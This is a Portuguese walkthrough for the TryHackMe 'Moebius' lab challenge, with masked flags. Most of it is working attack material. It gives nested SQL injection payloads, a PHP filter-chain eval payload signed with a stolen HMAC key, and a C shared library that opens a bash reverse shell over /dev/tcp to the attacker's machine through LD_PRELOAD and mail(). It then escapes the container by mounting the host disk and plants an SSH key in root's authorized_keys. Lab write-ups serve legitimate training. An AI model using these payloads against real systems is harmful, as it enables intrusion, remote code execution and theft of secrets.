# Moebius - guia de resolução

Sala: [Moebius](https://tryhackme.com/room/moebius) · Tipo: Challenge · Dificuldade: Hard

A sala encadeia SQLi em duas consultas, inclusão de arquivos com HMAC, filtros PHP e escape de contêiner. Use a Kali local na VPN do TryHackMe, inicie somente a Lab Machine e substitua `<IP>` e `<KALI_IP>` pelos endereços atuais.

## 1. Da SQLi ao leitor de arquivos

```bash
nmap -Pn -sC -sV -p 22,80 <IP>
curl -sG --data-urlencode 'short_tag=smart' "http://<IP>/album.php"
curl -sG --data-urlencode "short_tag=smart'" "http://<IP>/album.php"
```

A aplicação consulta `albums` pelo parâmetro `short_tag`, usa o `id` retornado em outra consulta à tabela `images` e calcula um HMAC-SHA256 para cada caminho de imagem. O filtro da primeira consulta bloqueia `/` e `;`, mas aceita o valor hexadecimal de uma string. A injeção aninhada abaixo faz a segunda consulta devolver um caminho escolhido e a página calcula o HMAC por nós:

```bash
PATH_TO_READ='php://filter/convert.base64-encode/resource=dbconfig.php'
HEX_PATH=$(printf %s "$PATH_TO_READ" | xxd -p -c 999)
PAYLOAD="jxf' UNION SELECT \"0 UNION SELECT 1,2,0x${HEX_PATH}-- -\"-- -"
curl -sG --data-urlencode "short_tag=$PAYLOAD" \
  "http://<IP>/album.php" > album.html
rg -o 'hash=[0-9a-f]{64}&path=[^"]+' album.html
```

Copie o `hash` associado ao caminho solicitado. `image.php` aceita `path` somente com HMAC válido; o wrapper `php://filter` devolve o código fonte em base64:

```bash
curl -sG --data-urlencode "hash=<HASH_DA_PAGINA>" \
  --data-urlencode "path=$PATH_TO_READ" \
  "http://<IP>/image.php" | base64 -d
```

Leia também `album.php` e `image.php` pelo mesmo método. Em `dbconfig.php`, anote `SECRET_KEY` e as credenciais do banco. O segredo é obtido da instância; não é preciso adivinhá-lo.

## 2. Transformar a inclusão em execução PHP

O [gerador de cadeias de filtros PHP](https://github.com/synacktiv/php_filter_chain_generator) constrói um caminho `php://filter/...` cujo `include` avalia o código desejado. Gere uma cadeia para `<?=eval($_GET[0])?>`, copie o caminho produzido e assine-o com a chave encontrada em `dbconfig.php`:

```bash
python3 php_filter_chain_generator.py --chain '<?=eval($_GET[0])?>' > chain-output.txt
# Copie somente a linha php://filter/... para filter-chain.txt
SECRET_KEY='<CHAVE_EXTRAIDA_DE_DBCONFIG>'
FILTER_PATH=$(cat filter-chain.txt)
HASH=$(python3 -c 'import hashlib,hmac,sys; print(hmac.new(sys.argv[1].encode(),sys.argv[2].encode(),hashlib.sha256).hexdigest())' "$SECRET_KEY" "$FILTER_PATH")
curl -sG --data-urlencode "hash=$HASH" --data-urlencode "path=$FILTER_PATH" \
  --data-urlencode '0=echo ini_get("disable_functions");' \
  "http://<IP>/image.php"
```

As funções `system`, `exec` e semelhantes estão desabilitadas. Para obter um shell, compile na Kali uma biblioteca compartilhada cujo construtor abre uma conexão reversa para `<KALI_IP>`:

```c
#include <stdlib.h>
void _init(void) {
    unsetenv("LD_PRELOAD");
    system("bash -c 'bash -i >& /dev/tcp/<KALI_IP>/443 0>&1'");
}
```

```bash
gcc -fPIC -shared -nostartfiles -o shell.so shell.c
python3 -m http.server 9000
nc -lvnp 443
```

Pela execução de PHP obtida com a cadeia, use `curl_init`/`curl_exec` e `file_put_contents` para gravar `shell.so` em `/tmp/shell.so`. Então execute este código PHP no parâmetro `0` de `image.php`:

```php
putenv('LD_PRELOAD=/tmp/shell.so');
mail('a', 'a', 'a', 'a');
```

A chamada a `mail` inicia outro programa com `LD_PRELOAD`, executando o construtor da biblioteca. Confirme o shell como `www-data` no contêiner.

## 3. Escape do contêiner e flag de usuário

`sudo -l` concede `NOPASSWD: ALL` a `www-data` **dentro do contêiner**. Entre como root nele e confirme a capacidade `cap_sys_admin`. Identifique o dispositivo que contém a raiz do host antes de montá-lo; na configuração documentada da sala é `/dev/nvme0n1p1`:

```bash
sudo -i
lsblk -f
grep CapEff /proc/self/status
mkdir -p /mnt/host
mount /dev/nvme0n1p1 /mnt/host
cat /mnt/host/etc/hostname
cat /mnt/host/root/user.txt
```

A primeira flag está em `/root/user.txt` **do host**, visível em `/mnt/host/root/user.txt` a partir do contêiner.

Resposta: `THM{ddb...}`

## 4. Voltar ao banco para a flag de root

O nome Moebius indica o retorno ao ponto inicial. No sistema de arquivos do host, examine `/root/challenge/docker-compose.yml` e `/root/challenge/db/db.env`. O segundo arquivo contém a senha de root do MariaDB, em outro contêiner. Com acesso ao host via SSH ou pelas ferramentas Docker disponíveis, entre no contêiner do banco e consulte a tabela `secret.secrets`:

```bash
docker ps
docker exec -it <CONTAINER_DB> mariadb -u root -p
```

```sql
SHOW DATABASES;
USE secret;
SHOW TABLES;
SELECT * FROM secrets;
```

Se precisar de shell no host, adicione sua **chave pública** a `/mnt/host/root/.ssh/authorized_keys` pelo acesso que já possui ao disco e entre por SSH com a chave privada correspondente. Remova a chave e os arquivos temporários da instância ao terminar.

Resposta: `THM{2ba...}`

## Perguntas e respostas mascaradas

| # | Pergunta | Resposta mascarada |
| --- | --- | --- |
| 1 | What is the value of the user flag? | `THM{ddb...}` |
| 2 | What is the value of the root flag? | `THM{2ba...}` |

## Arquivos auxiliares

O `shell.c`, o caminho gerado em `filter-chain.txt` e as respostas de `album.php` são artefatos locais da execução. O código e os comandos acima mostram como criá-los; nenhum arquivo pronto do repositório é necessário.
